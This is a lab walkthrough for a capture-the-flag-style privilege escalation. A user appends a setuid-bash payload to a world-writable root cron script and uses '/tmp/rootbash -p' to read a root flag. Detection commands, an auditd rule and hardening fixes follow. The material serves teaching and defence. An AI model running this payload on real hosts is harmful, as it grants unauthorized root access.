# C02 · Station A — Writable Cron Script

> **Chapter:** [[Chapter-02-Overview]] · **Host:** `hollow-backup-01` · **Foothold:** `labuser1 : password123`
> **Primitive:** append to a world-writable script that root's cron runs every minute.
> **Difficulty:** ★☆☆☆
> **This is also the canonical page for the SUID-bash primitive** — the one-liner at the end of nearly every cron and SUID station. Later stations will cross-link here instead of re-explaining it.

New to this format? Read [[How-A-Chapter-Works]] first, then come back. For the wider idea of "root's code on a timer," see [[Cron-Privesc-Reference]].

---

## 1. Mission brief

Hollow's nightly backup server tidies logs under a scheduled `rotate.sh` — a script that successive admins kept "fixing" with a `chmod` and never reverted. One of those fixes left the script world-writable, and root still runs it every minute. Append, wait, collect root.

---

## 2. Recon

You land as `labuser1`. Everything from here runs in that shell unless noted. Start with the only question that matters on a cron box: **what runs on a schedule, and as whom?**

```bash
cat /etc/crontab /etc/cron.d/* 2>/dev/null
ls -la /etc/cron.d
```

| Token | What it does |
|-------|--------------|
| `cat` | Print files to stdout. |
| `/etc/crontab`, `/etc/cron.d/*` | The system-wide crontab, plus drop-in crontab fragments (same format). The shell expands `*` to every file in the directory. |
| `2>/dev/null` | Redirect fd **2** (stderr) into the bit-bucket, so "No such file" noise does not drown the signal. |
| `ls -la` | Long listing (`-l`), including dotfiles (`-a`). Mode, owner, name — one line each. |

Expected output (truncated to Station A):

```text
$ cat /etc/cron.d/rtr-rotate
* * * * * root /opt/maint/rotate.sh
```

Decode the line field by field:

| Field | Value | Meaning |
|-------|-------|---------|
| minute | `*` | every minute |
| hour | `*` | every hour |
| day of month | `*` | every day |
| month | `*` | every month |
| day of week | `*` | every weekday |
| **user** | `root` | **the job runs as root** |
| command | `/opt/maint/rotate.sh` | the script cron executes |

The schedule file is root-owned and `0644` — you can't change it. But cron is only half the story; **what** it runs is the other half. Point your eyes at the file in the command field.

```bash
ls -la /opt/maint/rotate.sh
```
```text
-rwxrwxrwx 1 root root 115 ... /opt/maint/rotate.sh
```

Nine `rwx` characters: owner, group, **other**. All three are `rwx`. That is mode `0777` — anybody on the box, labuser1 included, can write to it. Root still owns it and cron still runs it as root.

Peek at the contents so you know what you're appending to:

```bash
cat /opt/maint/rotate.sh
```
```text
#!/bin/bash
# log tidy -- runs as root via cron
/usr/bin/find /var/log -type f -name "*.old" -delete 2>/dev/null
```

```bash
id
```
```text
uid=1000(labuser1) gid=1000(labuser1) groups=1000(labuser1)
```

You, `uid=1000`, can append to a file that `uid=0` will execute in under 60 seconds. That is the whole bug.

---

## 3. The flaw

**A script that root executes on a timer is world-writable (0777) — so any user can rewrite root's next action.**

---

## 4. The exploit

One line plants it. Two more commands collect root.

```bash
echo 'cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash' >> /opt/maint/rotate.sh
```

| Token | What it does |
|-------|--------------|
| `echo '…'` | Print the quoted string to stdout (no interpretation inside single quotes — safe for `$`, `&`, etc.). |
| `'cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash'` | The payload. `cp` copies the real bash to `/tmp`; `&&` chains "run the next command only if the previous one succeeded"; `chmod 6777` sets the mode of the copy (see the breakdown below). |
| `>>` | **Append** redirect. A single `>` would clobber the file — not fatal here since root re-runs it, but `>>` is the habit: you keep the real script intact and tack your line onto the end. |
| `/opt/maint/rotate.sh` | The file root will execute at the next tick. |

Now wait. The next minute boundary fires the cron. Verify the plant landed:

```bash
sleep 65
ls -la /tmp/rootbash
```
```text
-rwsrwsrwx 1 root root 1446024 ... /tmp/rootbash
```

Root has copied `/bin/bash` to `/tmp/rootbash`. Owner is `root`. Mode shows **`s`** in the owner-execute and group-execute slots — the setuid and setgid bits are on. Time to use them.

```bash
/tmp/rootbash -p
```
```text
rootbash-5.2# id
uid=1000(labuser1) gid=1000(labuser1) euid=0(root) egid=0(root) groups=0(root),1000(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

Done. Now unpack **why that payload works** — because every cron station, and most SUID stations, end with exactly these two commands.

### 4a. `chmod 6777` digit by digit

`chmod` mode `6777` is four octal digits. The shell passes them straight to `chmod(2)`, which translates each one to three bits:

| Digit | Bit name | What it does on an executable |
|-------|---------:|-------------------------------|
| `6` | setuid (4) + setgid (2) | On exec, the process's **effective UID** becomes the file's **owner UID**; effective GID becomes the file's **group GID**. |
| `7` | rwx for owner | Owner can read, write, execute. |
| `7` | rwx for group | Group members same. |
| `7` | rwx for other | Everyone else same — including you, `labuser1`. |

That last column is why *you* can execute the copy afterwards; the leading `6` is why doing so promotes you to root. See [[SUID-Privesc-Reference]] for the full theory; the one-sentence version is: *the setuid bit on a root-owned executable means "run this as root."*

### 4b. Why `cp` the real bash into `/tmp`

You could `chmod 6777 /bin/bash` directly and skip the copy, but you'd be touching a shared system binary every user and service relies on — a textbook way to get noticed. Copy once, own the copy, leave originals alone. `/tmp` is the DEST because it's writable by every user and the name doesn't collide.

### 4c. Why the `-p` flag is non-negotiable

Here is the detail that trips up roughly half of first-time exploiters.

When you `exec` a setuid-root program, the kernel sets your process's **effective UID** to 0. Bash, on startup, notices the mismatch — your **real UID** is still 1000 (labuser1), but your effective UID is 0 (root) — and treats that as suspicious. In its default privileged-shell mitigation, bash **drops the effective UID back to the real UID**. You get a shell, but you get a shell as labuser1.

`-p` (privileged mode) disables that mitigation. Bash keeps the inherited `euid=0` and starts the interactive shell with it. Without `-p`, you'd see this and curse at the universe:

```text
$ /tmp/rootbash
rootbash-5.2$ id
uid=1000(labuser1) gid=1000(labuser1) groups=1000(labuser1)
```

With `-p`, you see what you came for:

```text
$ /tmp/rootbash -p
rootbash-5.2# id
uid=1000(labuser1) gid=1000(labuser1) euid=0(root) egid=0(root) groups=0(root),1000(labuser1)
```

### 4d. Reading `id`: uid vs euid

The `id` output above says `uid=1000(labuser1) ... euid=0(root)`. Two different numbers, both real:

| Column | Meaning |
|--------|---------|
| `uid` (real UID) | Who logged in. Who gets billed by accounting. Who the parent process launched the shell as. |
| `euid` (effective UID) | **The one the kernel actually checks for permissions.** When `euid=0`, every `open`/`read`/`exec` syscall is checked as root. |

`euid=0` is root for every practical purpose that matters inside the shell. `cat /root/flag.txt` works because `open("/root/flag.txt", O_RDONLY)` is evaluated against your effective UID, and that is 0.

### 4e. Why the file must be owned by root

One more sanity point. `chmod 6777` on a file owned by `labuser1` would do nothing useful: the setuid bit would set the effective UID to 1000, which is who you already are. The whole trick only works because **root's cron** is the one that runs `cp /bin/bash /tmp/rootbash` — so the destination file is created with root as owner. The setuid bit then promotes anyone who executes it to the file's owner, which is root. If anything, this is the single most important fact about setuid: **it promotes to the owner, not to a fixed "root" value**, and the owner in this exploit is root only because root's cron created the file.

---

## 5. Why it works (the mechanic)

Three trust chains line up:

1. **cron trusts the file.** `/etc/cron.d/rtr-rotate` tells cron to run `/opt/maint/rotate.sh` as root every minute. cron does not read the script's permissions or verify an ACL — only *who owns the schedule file* (root does, 0644).
2. **Root trusts the content.** `/opt/maint/rotate.sh` was once a tidy little `find` one-liner. The admin's `chmod 777` left the content wide open. Nothing on the box checks what's actually inside the script between ticks.
3. **The kernel trusts setuid.** Once root's cron builds a root-owned, setuid copy of bash, the kernel's job is done: any user who `exec`s `/tmp/rootbash -p` gets `euid=0`.

You, `labuser1`, only ever write to a file. You never run anything as root directly. Root does the privileged work for you.

### Timeline

| Time | Who | What |
|-----:|-----|------|
| `T+0s` | labuser1 | `echo 'cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash' >> /opt/maint/rotate.sh` |
| `T+0..60s` | cron (as root) | Waits for the next minute boundary. |
| `T+~60s` | cron (as root) | `fork()` → `exec("/bin/bash", "/opt/maint/rotate.sh")`. Bash runs every line in the script, including the one you appended. |
| `T+~60s` | root (via bash) | `cp /bin/bash /tmp/rootbash` → `/tmp/rootbash` now exists, owned by root. |
| `T+~60s` | root (via bash) | `chmod 6777 /tmp/rootbash` → setuid+setgid+rwxrwxrwx. |
| `T+~61s` | labuser1 | `/tmp/rootbash -p` → shell with `euid=0`. |
| `T+~61s` | labuser1 | `cat /root/flag.txt` → `R2R{…}`. |

---

## 6. Pitfalls

Six snags that catch almost everyone exactly once.

### 6a. `/tmp` has the sticky bit — you can't delete root's rootbash

```bash
ls -ld /tmp
```
```text
drwxrwxrwt 1 root root 4096 ... /tmp
```

The trailing **`t`** in `drwxrwxrwt` is the sticky bit (octal `1000`). On a directory, the sticky bit means *only the file's owner (or root) may unlink or rename files in this directory, regardless of directory write permission.* That's why `/tmp` can be world-writable without anyone deleting anyone else's files.

Consequence: after the cron fires, `/tmp/rootbash` is owned by root. If you now try `rm /tmp/rootbash` as labuser1, it fails:

```text
$ rm /tmp/rootbash
rm: cannot remove '/tmp/rootbash': Operation not permitted
```

The fix is obvious once you remember: run the removal **from inside the new rootbash**, which is effectively root:

```bash
/tmp/rootbash -p -c 'rm -f /tmp/rootbash'
```

### 6b. `mkdir` before `cp` turns `/tmp/rootbash` into a directory

Some early readers "prepare the path" first:

```bash
mkdir /tmp/rootbash           # NO — don't
echo 'cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash' >> /opt/maint/rotate.sh
```

What happens on the next tick? `cp SRC DEST` has three modes (see 6c). When DEST is an **existing directory**, `cp` copies the SRC *into* that directory — so you now have `/tmp/rootbash/bash`, not `/tmp/rootbash`. Then `chmod 6777 /tmp/rootbash` sets setuid on the **directory**, which is meaningless for execution. Don't pre-create the destination. Let `cp` create the file itself.

### 6c. `cp SRC DEST` semantics

Internalise this table or you will keep stepping on it:

| Situation of DEST | What `cp SRC DEST` does |
|-------------------|-------------------------|
| DEST does not exist | **Create** DEST as a file with SRC's contents. |
| DEST is an existing **file** | **Overwrite** DEST with SRC's contents (preserving DEST's path). |
| DEST is an existing **directory** | **Copy** SRC *into* DEST → result is `DEST/<basename of SRC>`. |

The payload wants the first case. Don't pre-create DEST.

### 6d. Stale rootbash from a prior station

When you move on to Station B, C, D or E, you may still have `/tmp/rootbash` on disk from this one. That's fine — but if your Station B payload uses a *different* path and the cron fires on both, you'll have two files to clean up. More importantly, if you re-ran Station A and the chmod step failed for some reason, an older `/tmp/rootbash` with the setuid bit still set may *look* current but be out of date. Delete between stations (from a rootbash shell, see 6a) and re-plant cleanly:

```bash
/tmp/rootbash -p -c 'rm -f /tmp/rootbash'
```

Don't forget to **revert `/opt/maint/rotate.sh`** when you're done, or every subsequent cron tick keeps planting a rootbash:

```bash
/tmp/rootbash -p -c 'sed -i "/rootbash/d" /opt/maint/rotate.sh'
```

### 6e. Bash drops privileges without `-p`

Covered in 4c, worth repeating as a pitfall. `/tmp/rootbash` alone (no flag) will hand you a labuser1 shell and make you wonder why the exploit didn't work. It did work — you just asked for the shell wrong. The payload itself is fine; the primitive isn't. Always `-p`.

### 6f. `LD_PRELOAD` won't save a bad SUID plan

A common red herring: "If I can't get -p to behave, I'll just `LD_PRELOAD` my own library into rootbash." You can't. The dynamic linker **drops `LD_PRELOAD` and `LD_LIBRARY_PATH` for setuid binaries** precisely to stop that attack. Same goes for **writable RPATH** tricks against a SUID binary: `ld.so` sanitises `$ORIGIN`-style RPATH entries and drops writable ones when `AT_SECURE=1`. These are known escape hatches *only* on non-SUID invocations. If `-p` isn't giving you `euid=0`, check you really did `chmod 6777` and the file really is root-owned — don't reach for environment tricks.

---

## 7. Blue team: detect

Two one-liners will catch this exact bug class on any Linux box.

**Find world-writable files anywhere:**

```bash
find / -xdev -type f -perm -0002 ! -path '/proc/*' 2>/dev/null
```

| Token | What it does |
|-------|--------------|
| `find /` | Walk from filesystem root. |
| `-xdev` | Don't cross mount points. Keeps you off NFS and procfs noise. |
| `-type f` | Regular files only. |
| `-perm -0002` | Match files where **at least** the `other-write` bit (`0002`) is set. The leading `-` means "all of these bits," which with a single bit just means "this bit." Without the leading `-`, you'd match files whose mode is *exactly* `0002`, i.e. nothing. |
| `! -path '/proc/*'` | Skip `/proc`, where virtual files advertise odd modes. |
| `2>/dev/null` | Silence permission denials. |

**Cross-reference with scheduled jobs:**

```bash
grep -RhE '^[^#]*\s(/[^ ]+)' /etc/crontab /etc/cron.d 2>/dev/null \
  | awk '{for (i=1;i<=NF;i++) if ($i ~ /^\//) print $i}' \
  | sort -u \
  | xargs -r ls -la 2>/dev/null \
  | grep -E '^-.{7}w'
```

In English: pull every absolute path mentioned by `/etc/crontab` or `/etc/cron.d/*`, `ls -la` each one, and keep any line where the **other-write** bit (`w` in column 9 of the mode string, counted from `-`) is set. Any match is a Station A waiting to happen.

**auditd rule** for runtime detection — writes to the script trip an audit event:

```text
-w /opt/maint/rotate.sh -p wa -k rtr_cron_script
```

`-p wa` watches writes and attribute changes. `-k` tags matching records so you can filter with `ausearch -k rtr_cron_script`.

---

## 8. Blue team: fix

Two commands close this specific hole:

```bash
chown root:root /opt/maint/rotate.sh
chmod 0755 /opt/maint/rotate.sh
```

| Command | Why |
|---------|-----|
| `chown root:root` | Owner and group both root. The directory `/opt/maint` should match (`chown root:root /opt/maint && chmod 0755 /opt/maint`). |
| `chmod 0755` | Owner `rwx` (7), group `r-x` (5), other `r-x` (5). Everyone can run the script; only root can edit it. If no one but root needs to run it, go `0700`. |

Structural fixes that prevent the whole bug class on this host:

- **Store cron-run scripts under a root-only directory** (`/usr/local/sbin/`, `/opt/<app>/bin/`) whose mode is `0755` with `root:root` ownership. Service accounts never need to write scripts root executes.
- **CI/monitoring rule:** no file referenced by `/etc/crontab`, `/etc/cron.d/*`, or any `cron.*` directory may be group- or other-writable. One `find` in a nightly compliance job catches regressions.
- **Review after incident `chmod`s.** Every "I'll just 777 it to see if that was the problem" needs a ticket to revert within 24 hours, or it stays like that for years.

---

## 9. What you learned

- **A scheduled job is root's code on a timer.** The whole cron bug class reduces to: *what writable thing does this root job trust?* — the script (this station), its sourced config ([[C02-Station-B-Writable-Sourced-Config]]), its drop directory ([[C02-Station-C-Writable-Drop-Dir]]), a dir on its PATH ([[C02-Station-D-Cron-PATH-Hijack]]), or the filenames its wildcard expands ([[C02-Station-E-Tar-Wildcard-Injection]]).
- **`chmod 6777` + `/tmp/rootbash -p` is the universal payload.** Every station in Chapter 02 and most in [[Chapter-01-Overview]] end with exactly this one-two. Memorise it, understand the four octal digits (6=setuid+setgid, 777=rwx for everyone), and know why `-p` is mandatory.
- **`uid` vs `euid` is the whole SUID story.** Linux checks `euid` for permissions; setuid sets `euid` from the file's owner at exec; `-p` stops bash from undoing it. See [[SUID-Privesc-Reference]] for the deeper mechanics.
- **Permissions decay with time.** `chmod 777` is a maintenance band-aid that outlives the maintenance. Hunt for it on real engagements the same way you did here — `find … -perm -0002` crossed with anything privileged.
- **Sticky bit on `/tmp` is a defender's friend, not yours.** Plan cleanup with it in mind, not against it.

Next up: [[C02-Station-B-Writable-Sourced-Config]] — same ending (`rootbash -p`), but the writable thing is a config file the locked-down script `source`s. The script passed review; its *inputs* didn't.
